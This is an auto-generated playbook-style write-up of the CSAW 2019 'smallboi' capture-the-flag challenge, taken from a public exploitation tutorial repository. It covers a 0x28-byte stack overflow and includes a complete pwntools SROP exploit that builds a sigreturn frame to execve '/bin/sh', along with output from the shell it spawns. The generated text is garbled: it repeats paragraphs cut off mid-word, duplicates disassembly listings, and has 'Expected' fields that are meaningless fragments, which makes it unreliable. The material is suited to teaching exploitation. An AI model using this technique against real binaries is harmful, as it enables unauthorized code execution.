# Csaw 2019 Smallboi

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F937371CB8092DEC`
> Repository: guyinatuxedo/nightmare
> Original path: modules/16-srop/csaw19_smallboi/readme.md
> Source: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/16-srop/csaw19_smallboi/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** Unknown
**Difficulty:** 

## Description

So when we look at the binary in Ghidra, we see some interesting assembly: So we see a small amount of assembly instructions. We see that it starts at 0x4001ad, which it then calls the 0x40018c function. We see that that code there will make a read syscall, which will scan in 0x200 bytes worth of data. Looking at the layout of the stack (or just checking out the memory in gdb), we see that after 0x28 bytes of input from that read syscall we overwrite the return address. So we have a buffer overflow.

## Concept

So when we look at the binary in Ghidra, we see some interesting assembly: So we see a small amount of assembly instructions. We see that it starts at 0x4001ad, which it then calls the 0x40018c function. We see that that code there will make a read syscall, which will scan in 0x200 bytes worth of data. Looking at the layout of the stack (or just checking out the memory in gdb), we see that after 0x28 bytes of input from that read syscall we overwrite the return address. So we have a buffer overflow.

## Objective

Reproduce the documented solution for Csaw 2019 Smallboi and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reversing
- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

python, pwntools, gdb, checksec, file, ghidra

## Phases

### analysis: Reversing

So when we look at the binary in Ghidra, we see some interesting assembly: So we see a small amount of assembly instructions. We see that it starts at 0x4001ad, which it then calls the 0x40018c function. We see that that code there will make a read syscall, which will scan in 0x200 bytes worth of data. Looking at the layout of the stack (or just checking out the memory in gdb), we see that after 0x28 bytes of input from that read syscall we overwrite the return address. So we have a buffer overf

Documented artifact:
//
                             // .text
                             // SHT_PROGBITS  [0x40017c - 0x4001c9]
                             // ram: 0040017c-004001c9
                             //
                             **************************************************************
                             *                          FUNCTION                          *
                             **************************************************************
                             undefined FUN_0040017c()
             undefined         AL:1           
                             FUN_0040017c                                    XREF[3]:     004001e0, 00400218(*),
                                                                                          _elfSectionHeaders::00000090(*)  
        0040017c 55              PUSH       RBP
        0040017d 48 89 e5        MOV        RBP,RSP
        00400180 b8 0f 00        MOV        EAX,0xf

**Expected:** we see some interesting assembly: So we see a small amount of assembly instructions.

### exploitation: Exploitation

So we can get code execution. The problem now is what code will we execute? The binary has very little instructions with it, and isn't linked with libc: In addition to that, the Stack is not executable. However there is a function that will help us: This will make a sigreturn call, where the input is what is on the stack. What we can do is call this function, and provide a sigreturn frame as the input. This will allow us to perform an SROP attack. When we do this, the stack will shift by 0x8 byt

Documented artifact:
gef➤  vmmap
Start              End                Offset             Perm Path
0x0000000000400000 0x0000000000401000 0x0000000000000000 r-x /Hackery/pod/modules/16-srop/csaw19_smallboi/small_boi
0x0000000000601000 0x0000000000602000 0x0000000000001000 rw- /Hackery/pod/modules/16-srop/csaw19_smallboi/small_boi
0x00007ffff7ffb000 0x00007ffff7ffe000 0x0000000000000000 r-- [vvar]
0x00007ffff7ffe000 0x00007ffff7fff000 0x0000000000000000 r-x [vdso]
0x00007ffffffde000 0x00007ffffffff000 0x0000000000000000 rw- [stack]
0xffffffffff600000 0xffffffffff601000 0x0000000000000000 r-x [vsyscall]

**Expected:** return call, where the input is what is on the stack.

### exploitation: Exploitation (command 2)

So we can get code execution. The problem now is what code will we execute? The binary has very little instructions with it, and isn't linked with libc: In addition to that, the Stack is not executable. However there is a function that will help us: This will make a sigreturn call, where the input is what is on the stack. What we can do is call this function, and provide a sigreturn frame as the input. This will allow us to perform an SROP attack. When we do this, the stack will shift by 0x8 byt

Documented artifact:
//
                             // .text
                             // SHT_PROGBITS  [0x40017c - 0x4001c9]
                             // ram: 0040017c-004001c9
                             //
                             **************************************************************
                             *                          FUNCTION                          *
                             **************************************************************
                             undefined FUN_0040017c()
             undefined         AL:1           
                             FUN_0040017c                                    XREF[3]:     004001e0, 00400218(*),
                                                                                          _elfSectionHeaders::00000090(*)  
        0040017c 55              PUSH       RBP
        0040017d 48 89 e5        MOV        RBP,RSP
        00400180 b8 0f 00        MOV        EAX,0xf

**Expected:** return call, where the input is what is on the stack.

### exploitation: Exploitation (command 3)

So we can get code execution. The problem now is what code will we execute? The binary has very little instructions with it, and isn't linked with libc: In addition to that, the Stack is not executable. However there is a function that will help us: This will make a sigreturn call, where the input is what is on the stack. What we can do is call this function, and provide a sigreturn frame as the input. This will allow us to perform an SROP attack. When we do this, the stack will shift by 0x8 byt

Documented artifact:
//
                             // .rodata
                             // SHT_PROGBITS  [0x4001ca - 0x4001d1]
                             // ram: 004001ca-004001d1
                             //
                             s_/bin/sh_004001ca                              XREF[1]:     _elfSectionHeaders::000000d0(*)  
        004001ca 2f 62 69        ds         "/bin/sh"
                 6e 2f 73
                 68 00

**Expected:** return call, where the input is what is on the stack.

### exploitation: Exploit

Putting it all together, we have the following exploit: When we run it:

```text
from pwn import *

# Establish the target
target = process("./small_boi")
#gdb.attach(target, gdbscript = 'b *0x40017c')
#target = remote("pwn.chal.csaw.io", 1002)

# Establish the target architecture
context.arch = "amd64"

# Establish the address of the sigreturn function
sigreturn = p64(0x40017c)

# Start making our sigreturn frame
frame = SigreturnFrame()

frame.rip = 0x400185 # Syscall instruction
frame.rax = 59       # execve syscall
frame.rdi = 0x4001ca # Address of "/bin/sh"
frame.rsi = 0x0      # NULL
frame.rdx = 0x0      # NULL

payload = "0"*0x28 # Offset to return address
payload += sigreturn # Function with sigreturn
payload += str(frame)[8:] # Our sigreturn frame, adjusted for the 8 byte return shift of the stack

target.sendline(payload) # Send the target payload

# Drop to an interactive shell
target.interactive()
```

### exploitation: Exploit (command 2)

Putting it all together, we have the following exploit: When we run it:

```bash
python exploit.py
[+] Starting local process './small_boi': pid 3434
[*] Switching to interactive mode
w
 21:17:05 up 16 min,  1 user,  load average: 0.12, 0.19, 0.28
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
guyinatu :0       :0               21:00   ?xdm?  51.68s  0.01s /usr/lib/gdm3/gdm-x-session --run-script env GNOME_SHELL_SESSION_MODE=ubuntu /usr/bin/gnome-session --session=ubuntu
ls
exploit.py  readme.md  small_boi
$
```

## Source

- Repository: `guyinatuxedo/nightmare`
- Path: `modules/16-srop/csaw19_smallboi/readme.md`
- Commit: `c1d643aeade6893944fea413694dbd46f56fa197`
- URL: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/16-srop/csaw19_smallboi/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
